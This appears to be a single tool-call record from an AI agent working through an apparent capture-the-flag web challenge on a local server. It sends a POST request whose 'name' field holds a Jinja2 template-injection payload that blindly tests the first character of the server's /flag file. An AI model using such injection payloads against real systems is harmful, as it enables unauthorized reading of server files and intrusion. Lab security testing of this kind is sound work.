# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 验证open()在false分支是否返回302以分离条件求值与渲染异常

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示open()在条件中可安全求值，500表示open()本身被拦截","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if open('/flag').read()[0]=='z' %}{{7*7}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"验证open()在false分支是否返回302以分离条件求值与渲染异常","identifier":"test_open_false_branch_302","next_movements":[{"id":"fix_string_compare_false_branch","op":"doing"}]}
```

